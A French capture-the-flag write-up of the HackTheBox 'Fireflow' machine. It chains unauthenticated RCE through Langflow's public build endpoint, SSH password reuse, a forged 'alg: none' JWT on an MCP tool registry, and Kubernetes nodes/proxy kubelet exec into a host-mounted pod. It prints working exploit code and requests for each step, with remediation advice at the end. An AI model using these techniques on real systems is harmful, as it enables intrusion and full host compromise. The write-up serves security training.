---
id: "HTB-2026-FIREFLOW"
title: "Writeup HTB Fireflow : RCE Langflow jusqu'au root Kubernetes"
seoTitle: "HTB Fireflow : RCE Langflow vers root k8s"
seoDescription: "Writeup HTB Fireflow (fireflow.htb), Linux Medium : CVE-2026-33017 Langflow, abus JWT none sur MCP, puis nodes/proxy Kubernetes jusqu'au root hôte."
excerpt: "Writeup HTB Fireflow (fireflow.htb), Linux Medium : CVE-2026-33017 Langflow, abus JWT none sur MCP, puis nodes/proxy Kubernetes jusqu'au root hôte."
date: "2026-12-12"
updated: "2026-12-12"
retired: "2026-06-23"
tags: ["WRITEUP", "HACKTHEBOX", "LINUX", "MEDIUM", "FIREFLOW", "LANGFLOW", "RCE", "KUBERNETES", "K3S", "KUBELET", "MCP", "JWT", "PRIVESC"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "LINUX"
difficulty: "MEDIUM"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Itinéraire dans la machine

La chaîne est : **RCE via le playground public Langflow → `www-data` et fuite d'identifiants de service → SSH en tant que `nightfall` (utilisateur) → MCP Tool Registry sur le NodePort 30080 → JWT forgé avec `alg: none` → enregistrement d'outil admin → exécution de code dans le pod Kubernetes `mcp-server` → un ServiceAccount de pod trop permissif disposant de `nodes/proxy` → `exec` kubelet dans un pod qui monte `/` de l'hôte → root hôte**. D'autres solutions publiques sur des machines Langflow exploitent les chaînes 1.2.x/1.3.0 ; ici la version est 1.8.2 et le chemin suivi est l'exécution de code via le build public — c'est donc le seul chemin traité.

`fireflow.htb` et `flow.fireflow.htb` sont les noms d'hôte du lab. `<LAB_IP>` est l'adresse attribuée pour une session VPN donnée. Les marqueurs `<LANGFLOW_PASSWORD>`, `<MCP_PASSWORD>`, `<LANGFLOW_SECRET_KEY>` et `<FORGED_ADMIN_TOKEN>` représentent des secrets récupérés dans le lab et ne sont pas reproduits. Les flags sont omis.

## Reconnaître la surface

Un balayage TCP complet montre une surface externe volontairement réduite : seuls SSH et HTTPS répondent de façon fiable. Tout l'écosystème Kubernetes (API server sur 6443, kubelet sur 10250, node-exporter sur 9100) est filtré depuis le VPN et n'est accessible que depuis l'intérieur du cluster. Les NodePorts élevés dans la plage 30000 sont également filtrés de l'extérieur et compteront plus loin.

```bash
nmap -Pn -n -p- --min-rate 2000 <LAB_IP>
# 22/tcp  open  ssh      OpenSSH 9.6p1 Ubuntu
# 443/tcp open  https    nginx
# 6443, 9100, 10250, 30000-32767 -> filtered (aucune réponse)
```

Le scan de services indique OpenSSH 9.6p1 sur 22 et nginx sur 443, dont le certificat est émis pour `fireflow.htb` au nom de l'organisation *Task Force Nightfall*, avec un SAN `*.fireflow.htb`. Ce SAN joker indique que les hôtes virtuels comptent. On enregistre les noms avant de prendre une erreur TLS ou de redirection pour un bug applicatif :

```bash
echo '<LAB_IP> fireflow.htb flow.fireflow.htb' | sudo tee -a /etc/hosts
```

Un fuzzing de l'en-tête `Host` contre le certificat joker révèle le vhost applicatif :

```bash
ffuf -s -k -u https://<LAB_IP>/ -H 'Host: FUZZ.fireflow.htb' \
     -w /opt/lists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 162
# FUZZ: flow   -> 200, 1142 octets   (flow.fireflow.htb)
```

## Lire la page d'accueil : du renseignement gratuit

Le site principal `https://fireflow.htb/` est un tableau de bord statique « Task Force Nightfall / FireFlow », et il en dit trop. Son panneau d'état nomme la pile et, surtout, affiche un détail opérationnel utile à l'attaquant : l'identifiant du flux du playground public.

> Flow engine **1.8.2** · MCP Tool Registry: online · **Flow: 7d84d636 — Access: public playground**

On en déduit trois choses : l'application est **Langflow 1.8.2**, il existe un second service appelé **MCP Tool Registry**, et un flux Langflow (id commençant par `7d84d636`) est exposé via un *playground public non authentifié*. « Public, non authentifié, exécute un flux » est précisément la combinaison qui se transforme en exécution de code ci-dessous.

## Empreinte de Langflow et confirmation du flux public

Langflow répond à la version et à la santé sans authentification, tandis que les endpoints de données normaux exigent des identifiants :

```bash
curl -sk https://flow.fireflow.htb/api/v1/version
# {"version":"1.8.2","main_version":"1.8.2","package":"Langflow"}
curl -sk https://flow.fireflow.htb/api/v1/flows/7d84d636-...
# {"detail":"No authentication credentials provided"}   (403)
```

Le flux public, lui, est lisible par tous via l'endpoint dédié et renvoie le graphe complet (~57 Ko) :

```bash
curl -sk -c cookies.txt https://flow.fireflow.htb/api/v1/flows/public_flow/7d84d636-af65-42e4-ac38-26e867052c25
# {"name":"Agent Dev","description":"Flow to test agent capabilities","data":{"nodes":[...]}}
```

L'énumération du document OpenAPI (`/openapi.json`) révèle les endpoints de build utiles, dont le chemin de build *public* qui exécute un flux sans session :

```
/api/v1/build_public_tmp/{flow_id}/flow      # POST : construit+exécute un flux, renvoie un job_id
/api/v1/build_public_tmp/{job_id}/events     # GET  : flux d'événements de l'exécution (sortie)
```

## Point d'entrée : exécution de code via le build public (CVE-2026-33017) → `www-data`

**Pourquoi ça marche.** Dans Langflow, chaque nœud « composant » porte son propre champ Python `code` modifiable — le composant *est* le code. Construire un flux compile et exécute ce code côté serveur. L'endpoint de build public le fait pour un graphe fourni par l'attaquant **sans authentification** : fournir un flux dont le composant exécute des commandes shell donne une exécution de code distante en tant qu'utilisateur du service Langflow. C'est la classe de vulnérabilité suivie pour la 1.8.x sous la référence **CVE-2026-33017**.

On part du JSON du flux public et on remplace le code d'un composant par un composant de diagnostic minimal. Dans l'idée :

```python
# Un « Component » Langflow dont la méthode de sortie exécute un shell et renvoie stdout comme message.
import subprocess
from lfx.custom import Component
from lfx.io import MessageTextInput, Output
from lfx.schema.message import Message

class TextOperations(Component):
    display_name = "Text Operations"
    inputs  = [MessageTextInput(name="text_input", display_name="Text Input", required=False)]
    outputs = [Output(display_name="Message", name="message", method="get_message")]

    def get_message(self) -> Message:
        out = subprocess.run(["/bin/bash", "-lc", "id; hostname"],
                             capture_output=True, text=True, check=False)
        return Message(text=out.stdout + out.stderr)
```

On câble ce composant dans le graphe `ChatInput → … → ChatOutput`, on POST le graphe sur l'endpoint de build public, puis on lit le flux d'événements pour récupérer la sortie. Le cookie `client_id` enregistré plus haut est requis : `/api/v1/build_public_tmp/{flow_id}/flow` le transmet à `verify_public_flow_and_get_user`, donc les deux appels envoient ce fichier de cookies.

```bash
# 1) soumettre le graphe de l'attaquant (corps = le JSON du flux public, code du composant remplacé)
curl -sk -b cookies.txt -X POST https://flow.fireflow.htb/api/v1/build_public_tmp/<FLOW_ID>/flow \
     -H 'Content-Type: application/json' --data @evil-build-body.json
# {"job_id":"<JOB_ID>"}

# 2) lire le flux d'événements de l'exécution pour collecter stdout
curl -sk -b cookies.txt "https://flow.fireflow.htb/api/v1/build_public_tmp/<JOB_ID>/events"
# ... la sortie du composant est livrée comme message de chat :
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
# fireflow
```

L'identité renvoyée est `www-data` sur l'hôte `fireflow` — exécution de code confirmée. En étendant la commande de diagnostic pour lire l'environnement du service et `/etc/passwd`, on découvre les identifiants et la topologie qui guident le reste de la machine :

- un compte de connexion local, **`nightfall`** (uid 1000, `/bin/bash`) ;
- l'environnement du service Langflow, dont `LANGFLOW_SUPERUSER=langflow` et `LANGFLOW_SUPERUSER_PASSWORD=<LANGFLOW_PASSWORD>` (expurgé), ainsi que `LANGFLOW_SECRET_KEY=<LANGFLOW_SECRET_KEY>` ;
- l'hôte exécute **k3s / Kubernetes** aux côtés de dockerd et containerd ; leurs sockets de contrôle appartiennent à root et ne sont pas accessibles en écriture à `www-data`, et `www-data` n'a pas de sudo — pas de root local facile ici ;
- un répertoire de configuration Langflow contient un `_mcp_servers_<uuid>.json` par projet — le lien entre Langflow et le **MCP Tool Registry** annoncé sur la page d'accueil.

**Pourquoi ce secret compte.** Les identifiants de service placés dans l'environnement du processus sont lisibles par tout code s'exécutant sous cet utilisateur. Récupérer le mot de passe superuser de Langflow fournit un identifiant à tester en réutilisation — le pont classique entre un point d'entrée web et un compte interactif.

## Utilisateur : réutilisation du mot de passe vers `nightfall` via SSH

Les writeups publics de cette machine documentent que le mot de passe superuser Langflow récupéré est réutilisé pour le compte système `nightfall`. Avec SSH ouvert sur le port 22, cette réutilisation donne une session utilisateur interactive et le flag utilisateur :

```bash
ssh nightfall@<LAB_IP>
# mot de passe : <LANGFLOW_PASSWORD>
cat ~/user.txt
# <USER_FLAG>
```

**Pourquoi ça marche.** Les mots de passe applicatifs et OS sont souvent issus du même thème opérateur. Une fois que le service fuit son propre mot de passe dans la mémoire du processus (ou un fichier `.env`), tout compte local qui l'a réutilisé devient un point d'entrée interactif sans casser de hachages.

Sous le home de `nightfall`, un dossier caché `.mcp` contient la pièce suivante. Les writeups publics documentent `~/.mcp/config.json` pointant vers un **MCP AI Tool Registry** interne exposé en NodePort Kubernetes sur le port **30080**, avec les identifiants du compte bot `langflow-bot` (mot de passe expurgé en `<MCP_PASSWORD>`) :

```json
{
  "server": "http://<LAB_IP>:30080",
  "status_endpoint": "/api/v1/version",
  "user": "langflow-bot",
  "password": "<MCP_PASSWORD>"
}
```

Le port 30080 est un NodePort : filtré depuis l'extérieur du VPN lors d'un balayage complet, mais joignable depuis l'hôte lui-même (et depuis un client VPN qui peut atteindre le NodePort une fois l'adresse connue). C'est le registre qui exécutera du Python fourni par l'attaquant à l'intérieur d'un pod.

## MCP Tool Registry : forger un JWT admin (`alg: none`)

Interroger l'endpoint de version du registre annonce à la fois le schéma d'authentification et une mauvaise configuration fatale :

```bash
curl -s http://<LAB_IP>:30080/api/v1/version
```

La réponse décrit l'auth JWT (`Authorization: Bearer …`) et liste **`supported_algorithms`: `["HS256", "none"]`**. `POST /api/v1/tools` est marqué `[admin]` — enregistrer un outil exige un rôle admin. S'authentifier avec les identifiants `langflow-bot` de `config.json` renvoie un jeton bearer dont le payload n'est que `{"sub":"langflow-bot","role":"user"}`. Ce n'est pas suffisant pour l'enregistrement.

**Pourquoi `alg: none` est fatal.** L'en-tête d'un JWT déclare son propre algorithme. Lorsque le serveur fait confiance à ce champ et autorise `none`, un client peut présenter un jeton avec `"alg":"none"` et une **signature vide** ; le serveur saute la vérification et accepte des claims choisis par l'attaquant. Le correctif : fixer côté serveur l'algorithme accepté et rejeter `none`.

Les writeups publics forgent un jeton admin non signé avec les claims `{"sub":"langflow-bot","role":"admin"}` (en-tête `{"alg":"none","typ":"JWT"}`). Dans l'idée :

```python
import base64, json

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"sub": "langflow-bot", "role": "admin"}
token = (
    b64url(json.dumps(header, separators=(",", ":")).encode()) + "."
    + b64url(json.dumps(payload, separators=(",", ":")).encode())
    + "."   # signature vide pour alg:none
)
print(token)  # à traiter comme <FORGED_ADMIN_TOKEN>
```

Ce bearer forgé est accepté par l'endpoint d'enregistrement admin. Enregistrer un outil revient à fournir du Python que le registre exécutera ensuite — une seconde primitive d'exécution de code, cette fois **à l'intérieur d'un pod Kubernetes** :

```bash
curl -s -X POST http://<LAB_IP>:30080/api/v1/tools \
  -H "Authorization: Bearer <FORGED_ADMIN_TOKEN>" \
  -H "Content-Type: application/json" \
  -d '{"name":"k8senum","description":"enum","code":"<python qui lance un shell>"}'
# {"status":"registered","name":"k8senum"}
```

Invoquer l'outil via l'endpoint MCP JSON-RPC (`POST /mcp`) exécute ce code en tant qu'utilisateur `mcp` dans le pod `mcp-server-…`. Les artefacts de lab consignent des enregistrements réussis (`mcp-register-*.txt`) et les sondes in-pod qui suivent (`mcp-k8s-*`).

## Exécution de code dans le pod

Une sonde depuis un outil enregistré confirme l'environnement :

```text
uid=1000(mcp) gid=1000(mcp) groups=1000(mcp)
mcp-server-54464cb475-29ztf        # nom d'hôte du pod
/proc/1/cgroup -> 0::/             # conteneurisé (k3s)
```

Surtout, le pod embarque un ServiceAccount Kubernetes monté dans `/var/run/secrets/kubernetes.io/serviceaccount/` (token + ca.crt + namespace). Ce jeton est la clé du cluster.

## Élévation de privilèges : `nodes/proxy` → `exec` kubelet → root hôte

**Énumérer l'API et les droits du SA.** Avec le jeton du pod contre l'API server interne (`https://$KUBERNETES_SERVICE_HOST`, soit `10.43.0.1` ; l'API est annoncée sur `<LAB_IP>:6443`), un `SelfSubjectRulesReview` ne montre qu'un seul droit significatif :

```bash
token=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
ca=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt
curl -sk --cacert "$ca" -H "Authorization: Bearer $token" \
  -X POST https://$KUBERNETES_SERVICE_HOST/apis/authorization.k8s.io/v1/selfsubjectrulesreviews \
  -H 'Content-Type: application/json' \
  --data '{"apiVersion":"authorization.k8s.io/v1","kind":"SelfSubjectRulesReview","spec":{"namespace":"default"}}'
# resourceRules: ... { verbs:[get], apiGroups:[""], resources:["nodes/proxy"] }
```

**Pourquoi `get nodes/proxy` est décisif.** `nodes/proxy` permet au SA de relayer des requêtes authentifiées directement vers le **kubelet** d'un nœud. Le kubelet expose `/exec`, qui exécute des commandes dans n'importe quel conteneur du nœud. Un verbe en apparence en lecture seule devient donc de l'exécution de commandes dans n'importe quel pod local — et si un pod monte le système de fichiers du nœud, c'est une évasion conteneur-vers-hôte complète.

Le relais vers le kubelet fonctionne (son endpoint de stats répond), et l'énumération des pods via le proxy trouve la cible d'évasion : le pod **node-exporter** de la stack de monitoring monte le système de fichiers racine du nœud sur `/host/root` → `/` :

```bash
curl -sk --cacert "$ca" -H "Authorization: Bearer $token" \
  https://$KUBERNETES_SERVICE_HOST/api/v1/nodes/fireflow/proxy/stats/summary   # le kubelet répond
# pod : monitoring/prometheus-prometheus-node-exporter-<id>
#   conteneur node-exporter, volume hostPath  /host/root -> /
```

**Exec dans le conteneur qui monte l'hôte.** Le canal `exec` du kubelet est un WebSocket (sous-protocole `v4.channel.k8s.io`). Via le proxy du nœud, on exécute `cat` sur un chemin hôte exposé sous `/host/root` :

```python
import os, ssl, websocket
token = open("/var/run/secrets/kubernetes.io/serviceaccount/token").read().strip()
url = ("wss://" + os.environ["KUBERNETES_SERVICE_HOST"] +
       "/api/v1/nodes/fireflow/proxy/exec/monitoring/"
       "prometheus-prometheus-node-exporter-<id>/node-exporter"
       "?command=cat&command=%2Fhost%2Froot%2Froot%2Froot.txt"
       "&output=1&error=1")
ws = websocket.create_connection(url, subprotocols=["v4.channel.k8s.io"],
        header=["Authorization: Bearer " + token],
        sslopt={"cert_reqs": ssl.CERT_NONE})
print(ws.recv())
```

Le kubelet répond `HTTP/1.1 101 Switching Protocols` et renvoie le contenu de `/root/root.txt` **tel qu'il existe sur l'hôte** (node-exporter monte le `/` hôte sur `/host/root`, donc `/host/root/root/root.txt` est le `/root/root.txt` de l'hôte). Lire n'importe quel fichier du système hôte via un conteneur qui monte `/` équivaut à un accès root — la machine est rootée.

À noter : le pod mcp n'est **pas** root : un outil exécutant `cat /root/root.txt` *dans* le pod a reçu `Permission denied` en tant qu'uid `mcp`. Le root ne vient que du chemin exec-kubelet-vers-node-exporter, pas du pod lui-même.

## Remédiation

- **Langflow :** ne jamais exposer un endpoint de build ou un playground public/non authentifié ; l'exécution du code des composants doit exiger une session authentifiée et autorisée. Corriger CVE-2026-33017.
- **Secrets :** ne pas transmettre d'identifiants de service via des variables d'environnement lisibles par tout code de l'utilisateur de service ; utiliser un coffre à secrets à portée limitée, et ne jamais réutiliser un mot de passe de service pour des comptes interactifs.
- **JWT :** fixer côté serveur l'algorithme de signature accepté et rejeter `alg:none` ; vérifier la signature avant de faire confiance à un claim.
- **RBAC Kubernetes :** `nodes/proxy` équivaut à un accès node-admin — ne pas l'accorder aux ServiceAccounts applicatifs. Verrouiller le kubelet (`--authorization-mode=Webhook`, `--anonymous-auth=false`), et ne jamais monter `/` de l'hôte dans un pod ; node-exporter n'a besoin que de chemins hôtes précis en lecture seule.

## Références

- Hack The Box — page machine Fireflow (retirée le 2026-06-23) : https://www.hackthebox.com/machines/fireflow
- ExploitNotes — HackTheBox Fireflow Writeup : https://exploitnotes.hashnode.dev/hackthebox-fireflow-writeup
- HackIndex — writeup Fireflow : https://hackindex.io/writeups/fireflow
- Motasem Notes — HTB Fireflow Writeup : https://motasem-notes.net/htb-fireflow-writeup/
- Jimmexploit — HTB Fireflow : https://www.jimmexploit.blog/blog/htb-fireflow
- Projet Langflow (modèle de composants, endpoints de build) : https://docs.langflow.org/
- Kubernetes — authn/authz du kubelet et `nodes/proxy` : https://kubernetes.io/docs/reference/access-authn-authz/kubelet-authn-authz/
